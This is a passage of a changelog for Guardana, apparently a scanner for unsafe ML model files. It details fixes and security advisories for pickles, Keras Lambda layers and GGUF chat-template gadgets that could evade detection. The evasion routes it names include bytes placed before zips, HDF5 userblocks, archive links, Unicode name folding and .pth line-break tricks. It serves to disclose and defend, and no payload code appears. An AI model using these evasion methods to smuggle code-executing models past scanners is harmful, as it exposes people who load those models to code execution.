- **Files named `weights.` or `..keras` could scan clean on Python 3.14.** This moderate-severity advisory covers `guardana-core`, `guardana-rules` and `guardana-cli` `<= 1.7.2` and is patched in `1.8.0`. Guardana now reads suffixes from file names consistently across supported Python versions. The CLI image `ghcr.io/guardana/guardana` runs Python 3.14 and is affected. ([GHSA-vf76-gj87-f23x](https://github.com/guardana/guardana/security/advisories/GHSA-vf76-gj87-f23x))
- **A `torch.export` archive with a symbolic expression could scan clean even if unsafe to load.** This moderate-severity advisory covers `guardana-rules` `<= 1.7.2` and is patched in `1.8.0`. Guardana now reports such archives as "not scanned" and records an `unexamined_component` shortfall. ([GHSA-8g6x-7495-hqvh](https://github.com/guardana/guardana/security/advisories/GHSA-8g6x-7495-hqvh))

## [1.7.2] - 2026-12-16 — the twelfth patch release

### Fixed

- **Rule directories now record `.yaml` and `.yml` entries that fail to load in `errors`.** Broken symbolic links, links to directories and FIFOs were previously skipped, so a run could pass with a rule missing. The loader skips real subdirectories and opens rule files without waiting. Gate impact: an entry that was silently skipped now makes the run indeterminate (exit `2` instead of `0`) unless `fail_on.fail_on_error` is `false`.

- **The MCP client now closes each redirect response it follows without reading its body.** `urllib` previously read the entire redirect body into memory, and the 4 MiB limit applied only to the final reply. Gate impact: none.

- **Scans now read `.guardanaignore` only as a regular UTF-8 file of at most 1 MiB inside the scanned directory.** A symbolic link could previously put lines from a file outside the directory into the report. An invalid or unreadable ignore file now supplies no patterns and is reported as an unreadable source. The read uses one non-blocking open and reads at most 1 MiB plus one byte. See `GHSA-fqhp-8cxj-h9p9`. Gate impact: a link leading outside the directory still gives exit `2`, now without reading its target. Under the default `fail_on_error`, special files, oversized files, invalid UTF-8 and files that cannot be opened now give exit `2` instead of blocking, crashing with exit `5` or being silently ignored.

### Security

- **A `.guardanaignore` symbolic link could expose lines from a file outside the scanned directory in scan reports.** This moderate-severity advisory covers `guardana-core` `<= 1.7.1` and is patched in `1.7.2`. The scan now reads `.guardanaignore` only as a regular UTF-8 file of at most 1 MiB inside the scanned directory, directly or through a symbolic link that resolves inside it. Invalid or unreadable ignore files supply no patterns and are reported as unreadable sources. ([GHSA-fqhp-8cxj-h9p9](https://github.com/guardana/guardana/security/advisories/GHSA-fqhp-8cxj-h9p9))

## [1.7.1] - 2026-12-16 — the eleventh patch release

### Changed

- **Update collector, development and workflow dependencies.** In `uv.lock` and the collector image's `deploy/docker/collector-requirements.txt`, regenerated from `uv.lock`, `fastapi` moves from `0.165.1` to `0.166.0`, `uvicorn` from `0.55.0` to `0.56.0` and `psycopg` from `3.3.9` to `3.3.10` (`psycopg-binary` from `3.3.9` to `3.3.10`). `guardana-server` now requires `fastapi>=0.166.0` and `psycopg[binary]>=3.3.10`, and its `serve` extra requires `uvicorn>=0.56.0`. Development-only updates are `hypothesis` to `6.170.40` (the workspace's dev group now requires `hypothesis>=6.170.40`), the test dependency `a2a-sdk[http-server]` to `1.4.1` (pinned to `==1.4.1`) and `types-pyyaml` to `6.0.12.20261206` in the `guardana-core` dev group. The CodeQL and Scorecard workflows and the composite action in `action.yml` use `github/codeql-action` `v4.39.6`; the composite action's inputs are unchanged. The CLI image's `deploy/docker/cli-requirements.txt` is unchanged. No package is added to or removed from `uv.lock`. These updates came from Dependabot pull requests #496, #497, #498, #499, #500, #501 and #502. `typer` stays at `0.27.3`: `0.29` requires `pydantic`, which would add five packages to every `guardana-cli` install and to the CLI image, so #427 stays open. Gate impact: none.

### Fixed

- **Scan zip archives behind leading bytes and recognise Keras HDF5 models under more filenames.** A pickle in a zip behind other bytes could scan clean under names such as `.pt`, `.pth.tar` or `.dat`, even when a loader could open the zip. A Lambda layer could also scan clean in an HDF5 model saved as `.sav`, `.p` or `.dat`, or with no suffix behind a userblock ending past 64 KiB. For any file `guardana.supply_chain.pickle_opcode` reads that starts with other bytes, the rule checks for a zip end record within 69,654 bytes of the end. When `zipfile` opens the zip and torch's reader finds the declared central directory, the rule scans the members as it would in any zip. If `zipfile` opens it but torch's reader finds no central directory there, the rule scans only the sole file in a single-file zip or the entries that `torch.export.load` unpickles in its older format when the zip holds a `version` record. The rule reports the file as not scanned if "zip readers would disagree on its members" or if "a zip end record lies where torch's zip reader finds one, but the zip does not open; not scanned". Reading a zip behind other bytes does not count the file as examined. The check costs one extra read of up to the last 69,654 bytes per file that starts with other bytes, using the same open as the first 64 KiB read for a `.dat`, a file with no suffix or a codec name. `zipfile` probes only files with an end record. `guardana.supply_chain.keras_lambda` reads and the inventory lists HDF5 models saved as `.bin`, `.sav`, `.p`, `.model`, `.dat`, `.hdf`, `.weights` or `.tf`, or with no suffix, when the signature is at the start or after a userblock anywhere within the file. The signature check costs one read of up to 8 bytes at offset 0, at 512 and at each doubling up to the file's size. The model config read still covers the first 16 MiB. A larger HDF5 file under a newly read name is reported as not scanned with "only the first 16777216 bytes were read". A file read by content that opens as two forms can be a coverage shortfall even with all rules enabled and no findings. `.guardanaignore` no longer excludes a `.bin`, `.sav`, `.p`, `.model` or `.dat` file, or a file with no suffix, if it has an HDF5 signature after a userblock or a zip end record within 69,654 bytes of its end. See `GHSA-vvwq-m327-77pq`. Gate impact: affected scans that exited `0` now exit `1` when a gadget or Lambda layer is found, or `2` when a file is reported as not scanned or as a coverage shortfall.

- **Guardana now lists `.pt2` archives as `pytorch` model components and scans them for pickle opcodes.** A `.pt2` archive containing a pickle that runs code on load could previously scan clean with exit `0`. The rule reads members under the archive root as pickles by default, including sample inputs, `.pt` members under `extra/` and unrecognised members. It reads the serialised state, constants and example inputs (`.pt`, and `.json` for the first two) in archives with a top-level `version` record. It skips a payload under `data/weights/` or `data/constants/` only if a `*_config.json` at any depth under those directories marks it `use_pickle: false` and its name neither starts with `custom_obj_` or `opaque_obj_` nor ends in `.pt`. The rule resolves `path_name` as torch does, using `os.path.join` with the payload directory. It reads payloads marked `use_pickle: true`, unlisted payloads, and legacy `.pt` weights and constants. It also reads `custom_obj_*` and `opaque_obj_*` members, which `torch.export.load` unpickles regardless of their config. Payload configs, text records, other JSON members and text files under `extra/` are excluded from pickle scanning. An unreadable payload config produces "pt2 payload config cannot be read (<member>); not scanned". The rule reads the payloads that the config would have proven raw as pickles. In any zip the rule reads, regardless of its filename or `archive_format` record, it skips members whose path after the first directory starts with `data/aotinductor/`, `data/executorch/` or `data/mtia` and reports "pt2 archive holds code compiled for another runtime (<member>); not scanned". `torch._inductor.aoti_load_package` can load AOTInductor code from such a zip regardless of its filename or `archive_format` record. Every archive written by `torch.export.save` stores its sample inputs in a nested zip, which produces "zip member is a nested archive (<member>); not scanned" and leaves a coverage shortfall. Scanning costs the same as reading a `.pt` torch zip, with each payload config read once within the existing per-member bound. See `GHSA-w8h6-9rxg-j5jh`. Gate impact: a scan that previously exited `0` now exits `1` when a pickle imports a callable outside the allowlist, or `2` when nested sample inputs, compiled code for another runtime or an unreadable payload config leaves a coverage shortfall. A `.pt` or zip-based `.bin` holding AOTInductor code that previously exited `0` now exits `2`.

### Documentation

- **Clarify how single-turn fixtures handle multiple prompts (#442).** The guides explain that a single-turn fixture scripts one reply that every prompt in the rule receives, and that the fixture counts once however many prompts the rule has. The worked example helps rule authors read the fixture count of a rule with multiple prompts.

### Security

- **Catch pickles in zips behind leading bytes and Keras Lambda layers in HDF5 files missed by the scan.** This moderate-severity advisory covers `guardana-core` and `guardana-rules` `<= 1.7.0` and is patched in `1.7.1`. Guardana checks for zip end records under every name the pickle rule reads, reads HDF5 models under more filenames and checks for HDF5 signatures after userblocks throughout the file. It reports zips it cannot open or whose readers disagree as not scanned. ([GHSA-vvwq-m327-77pq](https://github.com/guardana/guardana/security/advisories/GHSA-vvwq-m327-77pq))

- **Pickles in `.pt2` archives could scan clean.** This moderate-severity advisory covers `guardana-core` and `guardana-rules` `<= 1.7.0` and is patched in `1.7.1`. Guardana now checks `.pt2` archives for pickle opcodes and reports coverage shortfalls, including compiled code for another runtime in any zip read by the rule. ([GHSA-w8h6-9rxg-j5jh](https://github.com/guardana/guardana/security/advisories/GHSA-w8h6-9rxg-j5jh))

## [1.7.0] - 2026-12-11 — the seventh minor release

### Added

- **Add the opt-in `--require-run-digest` flag to `guardana grade` (#439).** Use it to grade a recording only when at least one saved run beside it records the exact same exchanges digest. If no saved run supplies a match, `grade` prints an error to stderr and exits `3` before grading, writing a report, or contacting a judge. Gate impact: none without the flag.
- **Distinguish sources outside the collector stats window (#441).** The `/stats` response lists sources with only older submissions in `window.sources_outside`, so readers can distinguish them from sources that have never submitted, and sets `window.sources_outside_complete` to `false` when that list may be incomplete. The dashboard shows those sources below the counted ones and flags an incomplete list. After upgrading, run `guardana-collector migrate` to apply migration `0010`, which adds the index used to list sources for environment-pinned keys; `/readyz` returns `503` until then, and the index build blocks writes to stored submissions while it runs. A custom implementation of the collector's `Store` protocol passed to `create_app` must add `sources(scope, limit)`, which `/stats` calls. Gate impact: none (the change is limited to the collector's `/stats` response and dashboard).

### Changed

- **`guardana.testing.assert_target_conforms` reports when the suffix-case check has no files to sample (#438).** When `iter_files()` lists no file with a suffix, the helper emits a `UserWarning` or includes the same message as a note in `TargetContractError` if the target fails the contract. Gate impact: suites using `-W error` or pytest's `filterwarnings = error` may now fail on otherwise conforming targets that list no file with a suffix.
- **Update the development dependency `hypothesis`.** In `uv.lock`, `hypothesis` moves from `6.170.27` to `6.170.29`. The workspace's `dev` dependency group in `pyproject.toml` now requires `hypothesis>=6.170.29`. No Guardana distribution depends on `hypothesis` at runtime, and neither `deploy/docker/cli-requirements.txt` nor `deploy/docker/collector-requirements.txt` changes. No package is added to or removed from `uv.lock`. This update came from Dependabot pull request #434. `typer` stays at `0.27.3` because `0.29` requires `pydantic`, which would add five packages to every `guardana-cli` install and to the CLI image, so #427 stays open. Gate impact: none.

### Fixed

- **Read observation results files once (#437).** When `--producer` was omitted, `guardana import-observations` read the file twice, so a rewrite between reads could make format detection use different bytes from the import and digest. A single read under the existing size ceiling now supplies the bytes for format detection, the digest and the import, with or without `--producer`. Gate exit codes, report fields and the digest format stay the same, and files that stay unchanged during the run produce the same results.
- **Reject invalid `--interval` values in `guardana monitor` (#454).** The command rejects negative values, `NaN`, infinity, and values above `31536000` (365 days). It accepts finite values from `0` through `31536000` seconds, and `guardana.core.monitor.MonitorConfig` raises `ValueError` for the same values. Gate impact: a watch given an invalid interval now exits `3` (invalid usage) before sending any request. Before, it failed after its first cycle, usually with exit `5` ("internal error"), and a watch with `--max-cycles` `0` or `1`, which never waits, exited as its cycle did.
- **Percent-encode file paths in SARIF so GitHub code scanning reads them correctly (#455).** The renderer encodes each path segment and preserves `/` separators. For example, `100%.pkl` becomes `100%25.pkl`. Gate impact: none (exit codes are unchanged and the change is limited to the SARIF `uri` spelling of affected refs).
- **Use the generic document's declared `target` to name the saved observation run (#456).** `guardana import-observations` sets `run.target.ref` from `--target REF` if given, otherwise from the document's top-level `target` if present, and otherwise from `<producer>:<file>`. A declared URL is saved without userinfo or a fragment and with its query replaced by a digest placeholder, and other secret-shaped spans are redacted. garak and promptfoo files have no document-level target and keep their existing run names. Gate impact: exit codes are unchanged, and a `target` that is only whitespace now names nothing.
- **Fix garak imports that split records at Unicode line breaks inside JSON strings (#457).** `guardana import-observations` now reads records containing `U+2028`, `U+2029`, or `U+0085` as single records with `--producer garak` or automatic dialect detection. Malformed records still count as unreadable. Gate impact: claims stay `unverified` and exit codes are unchanged.
- **Follow zip and tar links to members whose names match once case and Unicode normalization are folded (#458).** When no member has a link target's exact name, `guardana.supply_chain.pickle_opcode` matches each step of the target path, directories included, with case and Unicode normalization folded, so it reads the member an unpacked link opens on a file system that folds them. Links were resolved by exact name only, so a model-named link to a pickle stored under a case variant could scan at exit `0`. When one member matches that way, the rule follows the link to it and also reports what it reports for a link to nothing. Several matches leave the link unresolved, even if one matches exactly, which is a coverage shortfall for a model name or a name judged by content. Gate impact: affected scans that previously exited `0` can exit `1` for a finding in the target member or `2` for a coverage shortfall.
- **Preserve baseline waivers when a rule reports a file as unverified (#452).** `guardana baseline update` could delete such a waiver, losing its reason and approver, and print `is fixed`, even though the rule never reached a verdict on that file. On path and `--target` runs, the update now preserves the waiver, its reason, and its approver and reports `kept: … unknown`. It does the same for waivers with no location when their rule reports any file as unverified. Gate impact: exit codes stay the same.
- **Fix false regression failures caused by combining severity and confidence from different findings (#451).** A regression with findings fails only when one finding meets both `fail_on.severity` and `fail_on.min_confidence`. A regression that lacks evidence to weigh still causes exit `1`. Gate impact: `guardana diff` and bounded `guardana monitor` gates can change from `1` to `0` if they failed solely because different findings met the two bars.
- **Make `guardana diff` exit `2` when either run contains a quality suite that declined to conclude and no baseline accepted that suite (#450).** The message names the suite and identifies the first or second run. Suites that concluded and ordinary unverified results are compared as before. Gate impact: a `guardana diff` gate over such runs can go from `0` or `1` to `2`. A bounded `guardana monitor` never goes from `0` to `2`, because a cycle that declined a suite already exits `2`, but it can go from `1` to `2` when its only failure was a regression the comparison found, such as a rule that stopped running.
- **Include the cycle's `run` block when `guardana monitor` forwards an alert (#453).** The block carries the cycle's start and end times, its request and token counts and a gate that is the worse of the cycle's own gate and its comparison with the first cycle, so a dashboard can tell a failed cycle from a stopped one and never counts an alert as a pass the watch did not reach. Gate impact: exit codes are unchanged, and the collector's `/stats` now counts each alert in `by_gate` under that gate, such as `fail` for a failed cycle or a rule that stopped running and `indeterminate` for a stopped cycle, instead of `not_recorded`.
- **Report Keras models as not scanned when leading bytes or unreadable data leave a coverage gap.** `guardana.supply_chain.keras_lambda` now checks the first 64 KiB of a `.keras` file that starts with neither a zip local file header nor the end record of an empty zip archive. `zipfile` finds the archive from its end, so Keras can read a clean config while `pickle.load`, `joblib.load` or `torch.load` read the leading bytes. The rule applies the same checks as for HDF5-named files and reports the applicable reason, either "begins with a pickle stream, which a pickle loader reads whatever follows it" or "begins with bytes a loader that opens files by content reads as a pickle stream, an array or an archive, whatever follows them". The reason is reported beside any `high` finding for a Lambda layer in the config, so waiving the finding leaves the coverage shortfall visible. The check costs one read of at most the first 64 KiB per `.keras` file. The rule also reports an unreadable `.keras` archive (including one whose `config.json` it leaves unopened because it uses a compression method other than stored or deflate, such as bzip2, LZMA or Zstandard), a Keras directory's `config.json` that does not parse, or a config nested too deeply to walk as not scanned beside any `high` finding for a Lambda marker in its raw bytes, so waiving that finding still leaves the unread config visible. The compression restriction prevents unbounded reads during decompression. Keras writes stored members, so the restriction leaves genuine files unaffected. A `.hdf`, `.weights` or `.tf` file that cannot be opened is reported as not scanned with the reason "file could not be read", as an `.h5` file is. Such files could pass silently because no other rule reads those names by content. See `GHSA-rh9f-8qp9-w32r`. Gate impact: Affected scans that exited `0` now exit `2` for a coverage shortfall, including when an existing baseline waives the Lambda finding, or `1` if another finding fails the run.
- **Read pickles in Keras archive members.** `guardana.supply_chain.pickle_opcode` now lists `.keras` members using only the zip central directory and applies the same bounds as for a plain `.zip`. It checks members named like models and checks other members for NPY or pickle starts. This covers files such as `archive/data.pkl` and object-array `.npy` files that `torch.load` or `np.load(..., allow_pickle=True)` can unpickle. Keras 3 releases earlier than 3.9 use `np.load(..., allow_pickle=True)` on the root `model.weights.npz` when `model.weights.h5` is absent, regardless of `safe_mode`. When those weights start as a zip, the rule decompresses each NPY member and checks each object array for its pickle stream. Numeric arrays cannot hold a pickle, but their decompressed bytes count toward the bounds. The rule skips members that are not NPY files because `np.load` returns them as raw bytes. If `model.weights.npz` is itself an NPY array or a pickle stream, the rule reads it as one. The rule checks bytes ahead of the zip data as a stream that `torch.load` or `pickle.load` would read. If the file does not start as a zip, the rule reads it from the start by content, as it does for a file with no suffix, whether or not zip data follows. A raw pickle saved as `model.keras` produces a finding. The rule reports a coverage shortfall when member checks hit their bounds or when the npz exceeds 64 MiB, cannot be listed or read, or has end records that disagree on where the central directory starts and that zip readers would resolve differently. The rule reports unreadable members and continues reading the others. It leaves unopened any `.keras` or npz member that uses a compression method other than stored or deflate; Keras and `np.savez` write stored members and `np.savez_compressed` writes deflate. It reports those members in one coverage shortfall per archive with their count and the first member's name, and continues reading the others. The restriction covers bzip2 and LZMA, which `zipfile` can decompress without bounding the bytes returned by a single read, as well as Zstandard. The rule reports a coverage shortfall starting with the array that takes total decompressed npz bytes past 64 MiB or past the remaining portion of the archive's 512 MiB decompression bound, whichever is lower. Each `.keras` costs one read of its first 512 bytes, one zip listing, reads of the first 4,096 bytes of up to 10,000 other members within 64 MiB including local headers, and decompression of npz arrays up to the bound. A `.keras` that does not start as a zip is also read from its start as a stream. See `GHSA-rh9f-8qp9-w32r`. Gate impact: Affected scans that exited `0` now exit `1` for a finding or `2` for a coverage shortfall. A genuine `.keras` with `model.weights.npz` larger than 64 MiB now exits `2` for a coverage shortfall. Genuine models with the default `model.weights.h5` or valid npz weights within the bounds stay clean.
- **Match zip and tar member names and link targets as unpacking tools do.** `guardana.supply_chain.pickle_opcode` treats backslashes as directory separators and drops trailing dots and spaces when recognizing model components it leaves unopened, such as `saved_model.pb` and a nested `model.tar.gz`, and names them in coverage shortfalls. Member names and each step of a link target use the same folding, including NFD, case, all Unicode default-ignorable code points and NTFS's match of dotless i (U+0131) to `i`. The rule reads every member whose name folds to the same unpacked file name. The `guardana-core` listing that detects model names in a plain `.zip` or tar uses the same name handling. Both the rule and the listing also judge a zip member's stored name as UTF-8 when its flag is clear, and read its Info-ZIP Unicode Path up to the first NUL, as `zipfile` does from Python 3.12 on. Unpacked names could previously hide pickles or model components from the scan, and the Unicode Path verdict could depend on the Python version. An ASCII name still takes one lowercase conversion, and a name outside ASCII takes a fixed number of folds per path step regardless of archive size. See `GHSA-v58m-crww-p4fp`. Gate impact: affected scans that previously exited `0` now exit `1` for a finding or `2` for a coverage shortfall.
- **Report zip and tar links that lead outside the archive or have missing targets.** `guardana.supply_chain.pickle_opcode` reports a coverage shortfall under a model name or a name judged by content when a symbolic link has no target member or directory, has an absolute target, or climbs above the archive's root with `..`. This matches directory scans, which report those links under any name. A tar link counts as missing if it opens no member or directory when unpacked at `/`, even if `tarfile` resolves it, and counts as leading outside the archive if it does so only after case and Unicode form are folded. In a plain tar, the rule also reads any member the link reaches when unpacked at `/` as a root file system and reports any pickle finding there beside the shortfall. The same handling applies to tar hard links with absolute or above-root targets unless a member's name matches the target exactly. It also applies to tar hard links whose targets climb with `..` out of a directory they name. The rule also checks the links of a zip named as a tar, which `bsdtar` extracts as a zip, restoring its links. It reports a zip link as unresolved when the target contains a backslash or resolution depends on whether backslashes in member names separate directories. These links could previously scan clean with the target unread. A link to a listed or implied directory gives no result of its own, and the rule reads the directory's members under their own names. The rule walks zip links twice, distinguishing case and Unicode forms in one walk and folding them in the other. It walks tar links four times, as `tarfile` reads them, as unpacked at `/` with exact names, as unpacked at `/` with folded names, and as unpacked elsewhere with folded names. Each walk follows each link once per archive within the existing bounds. See `GHSA-v58m-crww-p4fp`. Gate impact: links to missing targets and links with absolute or above-root targets under names the rule reads now exit `2`, unless a finding fails the run. The same applies under those names to a tar hard link whose target climbs out of a directory it names and to a tar link that `tarfile` resolves but that opens no member or directory when unpacked at `/`. Examples in a root file system tar include `etc/mtab` pointing to `/proc/self/mounts` and the suffixless `usr/bin/sh` pointing to `/usr/bin/busybox`. A directory scan of the unpacked tree also reports the latter link. A model-named tar link to a listed or implied directory now exits `0` when the link is the only issue, as in a zip.
- **Report GGUF models by header in zip, tar and compressed tar archives.** `guardana.supply_chain.pickle_opcode` names any member it reads that starts with `GGUF` in a coverage shortfall, including members read through links and members with names such as `model.pt`, `weights.pkl` or `model.joblib`. llama.cpp opens a GGUF model by its header regardless of its name, and the scanner leaves GGUF models unopened inside archives. These members could previously scan clean as plain data. For a name judged by content, the rule reads on within the existing per-member bound. It still checks the member as a pickle stream and reports any pickle finding. See `GHSA-v58m-crww-p4fp`. Gate impact: affected scans that previously exited `0` now exit `2` for a coverage shortfall or `1` for a finding.
- **Skip bzip2 and LZMA zip members and report the resulting coverage shortfall.** `guardana.supply_chain.pickle_opcode` opens only stored and deflate members. It reports one coverage shortfall per zip for bzip2 and LZMA members it would read, giving their count and the first member's name. In a plain `.zip`, this covers any such member within the peek limits, including `notes.txt`. In a zip named as a model, it covers every such member the rule would read. Zstandard keeps its own result. `zipfile` can decompress a member of a few hundred bytes with either method in a single unbounded read, exhausting the scanner's memory. The rule skips decompression for those member reads and checks the declared bytes of whole members only for deflate. The separate local-header walk still decodes bzip2 and LZMA within its existing bound. See `GHSA-v58m-crww-p4fp`. Gate impact: a plain `.zip` holding any bzip2 or LZMA member within the peek limits now exits `2`, unless a finding fails the run. A pickle in a bzip2 or LZMA zip member that previously exited `1` now leaves the run indeterminate at exit `2`, unless another finding fails it.
- **Reject ambiguous GGUF metadata keys and recognize GGUF models by their header under more filenames.** Older llama.cpp builds end metadata keys at the first NUL byte and keep the first entry for a repeated key. Guardana kept the whole key and the last entry, so a gadget in a default or named chat template could scan clean even though those builds rendered it. Current llama.cpp and the `gguf` Python package reject files with either kind of key. The `guardana-core` reader now rejects them too, and `guardana.supply_chain.chat_template` reports the file as not scanned with the reason "GGUF metadata key holds a NUL byte" or "GGUF metadata holds the same key twice". llama.cpp opens GGUF models by their header regardless of filename. A `.sav`, `.p`, `.model` or `.dat` file or a file with no suffix that starts with `GGUF` is now listed as a GGUF model component, and the rule reads its metadata as it reads a `.gguf` file. This costs one read of the first four bytes of each file under those names. The rule reads only string templates, so it now reports a GGUF file as not scanned if `tokenizer.chat_template` or `tokenizer.chat_template.<name>` holds any other type of value, with the reason "<key> is not stored as a string". See `GHSA-2x8p-g558-4grj`. Gate impact: affected scans that exited `0` now exit `1` when the rule finds a gadget or `2` when it reports the file as not scanned. A repeated template key with a gadget in the later entry moves from exit `1` to exit `2`.
- **Handle `.pth` line breaks, encoding, `..` and NUL bytes when pinning editable installs.** In Python 3.11 and Python 3.12 before 3.12.4, a `.pth` line ends only at a newline and a line starting with `import ` executes whole. Python 3.12.4 and later also end lines at a vertical tab, a form feed, `\x1c`, `\x1d`, `\x1e`, `\x85`, `U+2028` and `U+2029`. Guardana now leaves the distribution unpinned for any of those characters with the reason "its <name> holds a line break that only some Python versions end a line at". Python 3.11 and Python 3.12 before 3.12.4 decode `.pth` files using the locale's encoding and read a byte order mark as part of the first line, so the same bytes can import a different module or name a different directory. A `.pth` file containing a character outside ASCII, including a byte order mark, now leaves the distribution unpinned with the reason "its <name> holds a character outside ASCII, which Python versions read differently". Since setuptools writes `.pth` files in the locale's encoding, an editable install whose `.pth` file names a project path with a character outside ASCII stays unpinned. A file that is invalid UTF-8 still leaves the distribution unpinned because the file cannot be read. Guardana now removes `..` steps in `.pth` paths before following symlinks, matching Python's `site` in Python 3.11 through 3.14. A path that leads outside the project leaves the distribution unpinned with the existing reason "its <name> loads code from <line>, outside the directory it was installed from". Setuptools finder paths are still followed as written, as they are by Python's import system. A `.pth` path containing a NUL byte now leaves the distribution unpinned with the reason "its <name> names a path holding a NUL byte". See `GHSA-f6rc-cjhq-99gg`. Gate impact: Affected `recipe lock` and `recipe lock --check` runs that exited `0` now exit `2`, and `recipe run` records the distribution as unpinned. A run that exited `5` on a NUL byte now exits `2`.
- **Scan GGUF chat templates in `.bin` files that start with `GGUF` (#459).** The `guardana.supply_chain.chat_template` rule reports Jinja code-execution gadgets as `CRITICAL` or `HIGH` findings (exit `1`). Unreadable metadata produces "Chat template not scanned" and a coverage shortfall (exit `2`). A clean or absent template leaves the file examined. A GGUF saved as `.bin`, `.sav`, `.p`, `.model` or `.dat` or with no suffix is not counted as examined if its first 64 KiB cannot rule out a pickle stream that imports a callable or a tar archive, or if it holds an HDF5 signature or a zip end record signature where readers look for one, so the run reports it as an unexamined component unless another rule reads it. Gate impact: a GGUF `.bin` can move a scan from exit `2` to `0`, or to `1` if its template contains a gadget. A GGUF `.bin` that also contains an HDF5 signature can move a scan from exit `0` to `1`. A scan holding a GGUF that may also open as one of those forms exits `2` unless another rule reads that file.

### Documentation

- **Clarify nested archive coverage in the scan documentation (#460).** A nested archive under an archive name, such as `inner.zip`, is never opened, so a pickle inside it can leave the scan at exit `0` without reporting the gap. A nested archive under a model name, or under a name judged by content that is not an archive name, such as a suffixless name, is a coverage shortfall (exit `2`). No behaviour changes.

### Security

- **Report hidden pickles and Keras scan coverage gaps.** This moderate-severity advisory covers `guardana-rules` `<= 1.6.1` and is patched in `1.7.0`. A `.keras` file with leading bytes that another loader reads by content, a model with an unread config, or a `.hdf`, `.weights` or `.tf` file that could not be opened could scan clean. A `.keras` with a clean config could also scan clean with a pickle in an object array in the root `model.weights.npz` or in another member that a loader unpickles by content, such as a torch-style `archive/data.pkl` or an object-array `.npy`. A small `.keras` whose `config.json` was compressed with bzip2 or LZMA could exhaust the memory of the machine running the scan. The rules now report these pickles as findings and these gaps as coverage shortfalls, even when a baseline waives a Lambda finding. ([GHSA-rh9f-8qp9-w32r](https://github.com/guardana/guardana/security/advisories/GHSA-rh9f-8qp9-w32r))
- **Report pickles and models that zip and tar member names, links and compression hid.** This moderate-severity advisory covers `guardana-rules` and `guardana-core` `<= 1.6.1` and is patched in `1.7.0`. Member names and link targets could scan clean even when the unpacked names exposed pickles or unexamined model components. Links with missing targets, links leading outside the archive, links whose resolution depends on how extraction treats backslashes, and links in zips named as tars could also scan clean under names the rule reads. So could tar hard links whose targets climb with `..` out of a directory they name and tar links that `tarfile` resolves but that open no member or directory when unpacked at `/`. GGUF models could scan clean under names the rule reads, and bzip2 or LZMA zip members could exhaust scanner memory. The pickle rule and the `guardana-core` archive listing apply the same unpacked-name matching, including interpreting zip names as UTF-8 when the flag is clear and reading Info-ZIP Unicode Paths up to the first NUL. The pickle rule reports coverage shortfalls for unresolved or outside links under names it reads, including tar links that open no member or directory when unpacked at `/`. It also reports coverage shortfalls for tar hard links under those names whose targets climb with `..` out of a directory they name, any member it reads that starts with `GGUF`, including tensor storage beside a PyTorch `data.pkl`, and bzip2 or LZMA zip members it would otherwise read. ([GHSA-v58m-crww-p4fp](https://github.com/guardana/guardana/security/advisories/GHSA-v58m-crww-p4fp))
- **Catch GGUF chat templates that could scan clean.** This moderate-severity advisory covers `guardana-core` and `guardana-rules` `<= 1.6.1` and is patched in `1.7.0`. Gadgets could scan clean when older llama.cpp builds resolved NUL-containing or repeated GGUF metadata keys differently from Guardana, or when Guardana omitted a GGUF model saved as `.sav`, `.p`, `.model` or `.dat` or with no suffix. Guardana now reads GGUF files saved under those names and reports files with NUL-containing or repeated metadata keys as not scanned. ([GHSA-2x8p-g558-4grj](https://github.com/guardana/guardana/security/advisories/GHSA-2x8p-g558-4grj))
- **Editable installs could be pinned despite running code outside the pin.** This low-severity advisory covers `guardana-core` `<= 1.6.1` and is patched in `1.7.0`. In Python 3.11 and Python 3.12 before 3.12.4, a `.pth` file could run code outside the pin because Python executed an `import ` line whole where Guardana split it at one of the eight line endings recognized by Python 3.12.4 and later, or because Python used the locale's encoding and read a byte order mark as part of the first line, which could change the module imported or the directory added. In Python 3.11 through 3.14, `site` removes `..` steps before following symlinks, so it could add a directory outside the project when Guardana followed the symlink first and pinned a directory inside the project. `recipe lock` now leaves the distribution unpinned if its `.pth` file contains a vertical tab, a form feed, `\x1c`, `\x1d`, `\x1e`, `\x85`, `U+2028`, `U+2029` or any character outside ASCII, including a byte order mark, or if a `.pth` path leads outside the project when resolved in the same order as `site`. ([GHSA-f6rc-cjhq-99gg](https://github.com/guardana/guardana/security/advisories/GHSA-f6rc-cjhq-99gg))

## [1.6.1] - 2026-12-08 — the tenth patch release

### Changed

- **Update PyYAML, collector, development and workflow dependencies.** In `uv.lock` and the CLI image's `deploy/docker/cli-requirements.txt`, regenerated from `uv.lock`, `pyyaml` moves from `6.0.3` to `6.0.4`. `guardana-core` and `guardana-cli` now require `pyyaml>=6.0.4`, up from `pyyaml>=6` and `pyyaml>=6.0`, respectively. PyYAML `6.0.4` fixes exponential expansion of YAML merge keys. Guardana reads profiles, baselines and packs as YAML. In `uv.lock` and the collector image's `deploy/docker/collector-requirements.txt`, `fastapi` moves from `0.165.0` to `0.165.1` and `uvicorn` from `0.54.0` to `0.55.0`. `guardana-server` now requires `fastapi>=0.165.1` and its `serve` extra requires `uvicorn>=0.55.0`. Development-only updates are `httpx` to `0.29.0` (the collector's test group now requires `httpx>=0.29.0`), `ruff` to `0.17.6`, `hypothesis` to `6.170.27`, the test dependency `a2a-sdk[http-server]` to `1.4.0` and `filelock` to `4.3.0`. `pre-commit` depends on `filelock` through `virtualenv`. The update clears GHSA-6hxh-7x44-pwfg, which `uv audit` reported for `filelock` `4.2.4`. Workflows and the composite action in `action.yml` use `astral-sh/setup-uv` `v10.4.2`. The CodeQL and Scorecard workflows and `action.yml` use `github/codeql-action` `v4.39.5`. The composite action's inputs are unchanged. No package is added to or removed from `uv.lock`. These updates came from Dependabot pull requests #425, #428, #429, #430, #431, #432, #433, #434, #435 and #436. `typer` stays at `0.27.3` because `0.29` requires `pydantic`, which would add five packages to every `guardana-cli` install and to the CLI image, so #427 stays open. Gate impact: none.

### Fixed

